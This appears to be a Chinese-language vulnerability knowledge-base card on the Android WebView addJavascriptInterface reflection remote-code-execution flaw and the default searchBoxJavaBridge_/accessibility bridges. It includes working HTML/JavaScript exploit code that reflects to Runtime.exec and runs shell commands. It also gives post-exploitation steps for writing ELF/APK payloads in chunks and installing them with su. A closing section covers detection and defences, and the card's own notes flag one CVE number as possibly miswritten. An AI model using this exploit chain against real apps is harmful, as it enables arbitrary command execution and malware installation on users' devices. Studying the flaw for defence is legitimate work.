---
id: mobile-android-webview-addjavascriptinterface-reflection-runtime-exec
title: Android WebView addJavascriptInterface 反射 Runtime.exec：远程页面遍历 window 找到 Java 映射对象执行命令，及 searchBoxJavaBridge_/accessibility 默认桥 CVE
type: scenario
domain: mobile
path: mobile/android
technique: android-webview-js-interface-reflection-rce
aliases:
- WebView 远程代码执行
- addJavascriptInterface RCE
- CVE-2012-6336
- searchBoxJavaBridge_ 接口
- accessibilityTraversal 接口
- getClass forName Runtime
tags:
- android
- webview
- javascriptinterface
- reflection
- rce
- cve-2012-6336
- cve-2014-1939
- cve-2014-7224
- mobile
cve:
- CVE-2012-6336
- CVE-2014-1939
- CVE-2014-7224
affected_versions: 'CVE-2012-6336: Android <= 4.1.2；CVE-2014-1939: Android <= 4.3.1；CVE-2014-7224: Android <= 4.4（原文标注）'
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V815
  verified_at: '2026-11-15T12:30:20+08:00'
  notes: 已对照原文与3图核对：图01 本地 js.html 点击后 Toast 'Message From Js'；图02 探测页输出存在漏洞接口 searchBoxJavaBridge_ 与 main；图03 反射 exec(["/system/bin/sh","-c","ls -al /sdcard"]) 回显 sdcard -> /mnt/sdcard，证明命令执行。卡内 API17/@JavascriptInterface、三个 CVE 区间（CVE-2012-6336 Android<=4.1.2、CVE-2014-1939 Android<=4.3.1、CVE-2014-7224 Android<=4.4）、BrowserFrame.java/AccessibilityInjector.java 默认桥、分块 echo -n 写 ELF/APK 后 pm install 均逐字与原文一致（CVE 编号按原文保留；注：业界常见 Android WebView 反射 RCE 编号为 CVE-2012-6636，原文写作 CVE-2012-6336，按任务要求未改，供后续查证）。affected_versions 已按原文写入（3 个区间）。dedup 最高 related 为 WebView JSBridge 任意 origin 凭证窃取卡（0.8906）及 deeplink 注入卡，机制与最终危害不同，非重复。原文称 shellcode 过大时 WebView 会卡住、作者分步注入属实验性步骤，卡内如实标注。未验证点：无实体 Android 4.1 环境复测。
---

## 一句话结论

应用用 `addJavascriptInterface` 把 Java 对象映射进 WebView 的 JS `window` 后，只要 WebView 加载了攻击者可控的页面，JS 就能遍历 `window` 找到带 `getClass` 的映射对象，经反射调用 `java.lang.Runtime.exec` 以 App 进程权限执行任意命令；Android 4.4 及以下的系统默认桥（`searchBoxJavaBridge_`、`accessibility`/`accessibilityTraversal`）同样可被这样利用。

## 原理

- **JS 与 Java 桥**：`addJavascriptInterface(obj, "name")` 把 Java 对象挂到页面 `window.name` 上，页面 JS 可直接调用其方法。API 17 以下不强制 `@JavascriptInterface` 注解，任意 public 方法都能被 JS 调到；API 17 起必须注解。
- **反射逃逸**：JS 拿到的 Java 对象具有 `getClass()`。攻击脚本遍历 `window` 中所有对象，检测 `"getClass" in window[obj]`，再调用 `window[obj].getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec(cmdArgs)`，即可执行系统命令并读取 `InputStream` 回显。这条链不依赖被测 App 暴露任何危险方法，只要有桥对象就能沿 `getClass` 反射到 JDK 类。
- **攻击面**：WebView 加载远程 HTTP 页面（可被 MITM/攻击者服务器替换）或加载可被篡改的本地 HTML 时，恶意 JS 就会在 App 内执行；命令以 App 的 UID 运行，可读写 App 私有目录、执行可执行文件，`su` 可用时可静默安装 APK。
- **系统默认桥**：
  - CVE-2012-6336（Android <= 4.1.2）：`addJavascriptInterface` 未做注解/白名单校验，任意映射方法可调；
  - CVE-2014-1939（Android <= 4.3.1）：`BrowserFrame.java` 默认注入 `searchBoxJavaBridge_` 桥；
  - CVE-2014-7224（Android <= 4.4）：`AccessibilityInjector.java` 默认注入 `accessibility`/`accessibilityTraversal` 桥，开启辅助功能中的第三方服务后可触发。
- **为什么成立**：桥接对象本身就是 JS 可访问的 Java 反射入口，注解机制只是限制“哪些方法可直接调用”，并未阻断 `getClass` 反射链；漏洞最终随 Android/WebView 版本升级与默认接口移除而收敛。

## 触发条件

- App 的 WebView 开启了 JavaScript（`setJavaScriptEnabled(true)`），并调用了 `addJavascriptInterface`（或处在带默认桥的旧 Android 版本）。
- WebView 加载攻击者可控的 URL/HTML：远程 HTTP 页面被劫持、App 通过 deeplink 加载外部 URL、或本地 HTML 可被改写。
- 未注解方法的利用要求 Android <= 4.1.2；默认桥利用要求对应版本区间，`accessibility` 系还需系统/第三方辅助服务开启。
- 用户打开被注入页面（或 App 启动即加载）。

## 利用步骤

1. 确认 WebView 是否加载外部可控页面（抓包看 URL、deeplink 参数、MITM HTTP 流量），并确认启用 JS 与 JS 桥。
2. 投递探测页：遍历 `window`，对每个对象 `try { if ("getClass" in window[obj]) window[obj].getClass() }`，把命中对象名输出到页面，识别 `main`、`searchBoxJavaBridge_`、`accessibility` 等桥。
3. 投递 EXP：对命中对象反射取 `java.lang.Runtime`，`exec(["/system/bin/sh","-c","ls -al /sdcard"])` 并读取 `getInputStream()` 回显，确认命令执行。
4. 后利用：把 ELF/APK 载荷按 `\x` 十六进制分块，用 `sh -c "echo -n '...' > path"` / `>>` 分步写入 App 可写目录，`chmod 755` 后执行；或写 APK 分块后用 `su -c "pm install -r"` 安装。
5. 载荷过大时 WebView 渲染会卡住，需像原文一样分多段追加写入。

## PoC

探测页（原文）：

```html
<script type="text/javascript">
for (var obj in window) {
    try {
        if ("getClass" in window[obj]) {
            try { window[obj].getClass(); document.write(obj + "<br/>"); } catch(e) {}
        }
    } catch(e) {}
}
</script>
```

命令执行（原文）：

```html
<script type="text/javascript">
function getContents(inputStream) {
    var contents = "", b = inputStream.read();
    while (b != -1) { contents += String.fromCharCode(b) + "\n"; b = inputStream.read(); }
    return contents;
}
function execute(cmdArgs) {
    for (var obj in window) {
        if ("getClass" in window[obj]) {
            return window[obj].getClass().forName("java.lang.Runtime")
                .getMethod("getRuntime", null).invoke(null, null).exec(cmdArgs);
        }
    }
}
document.write(getContents(execute(["/system/bin/sh", "-c", "ls -al /sdcard"]).getInputStream()));
</script>
```

原文在 Android 4.1 测试机上的探测页命中 `searchBoxJavaBridge_` 与自定义 `main`，EXP 成功回显 `ls -al /sdcard` 结果。

## 变体与关联

- 默认桥清理：旧版本可 `removeJavascriptInterface("searchBoxJavaBridge_")`、`removeJavascriptInterface("accessibility")`、`removeJavascriptInterface("accessibilityTraversal")`。
- 载荷投递变体：分块 `echo -n` 写 ELF 后 `chmod +x` 执行；分块写 APK 后 `pm install`；WebView 加载 `file:///android_asset/` 本地页时若 HTML 可篡改同样可利用。
- 关联：[[mobile-android-webview-jsbridge-arbitrary-origin-credential-theft]]（同组件 JSBridge 任意页面凭证窃取）、[[mobile-android-exported-deeplink-webview-externalauth-callback-xss]]（导出 deeplink 把外部 URL 送进 WebView）、[[mobile-android-intent-redirect-webview-cookie-stored-xss-file-symlink]]（WebView 加载不可信页面后的利用）。
- 边界：Android 4.2+ 无注解方法不可调、默认桥已移除、WebView 只加载固定可信 HTTPS 且校验证书、HTML 内置 APK 且完整性校验时，该链不成立。

## 检测与防御

- 检测：WebView 请求中出现包含 `getClass`/`forName("java.lang.Runtime")`/`getRuntime` 的页面或脚本；App 内 WebView 进程创建 `sh` 子进程、访问 `/sdcard` 或私有目录写 ELF/APK；静态扫描 `addJavascriptInterface` + `setJavaScriptEnabled(true)` 组合。
- 防御：尽量不要使用 `addJavascriptInterface`；必须使用时只向内置可信 HTML 暴露最小接口，接口方法加 `@JavascriptInterface` 且不暴露危险反射能力；远程页面用 HTTPS 并校验证书，加载前做域名白名单与 HTML 完整性校验；旧系统移除默认桥；及时升级 Android System WebView/系统版本。
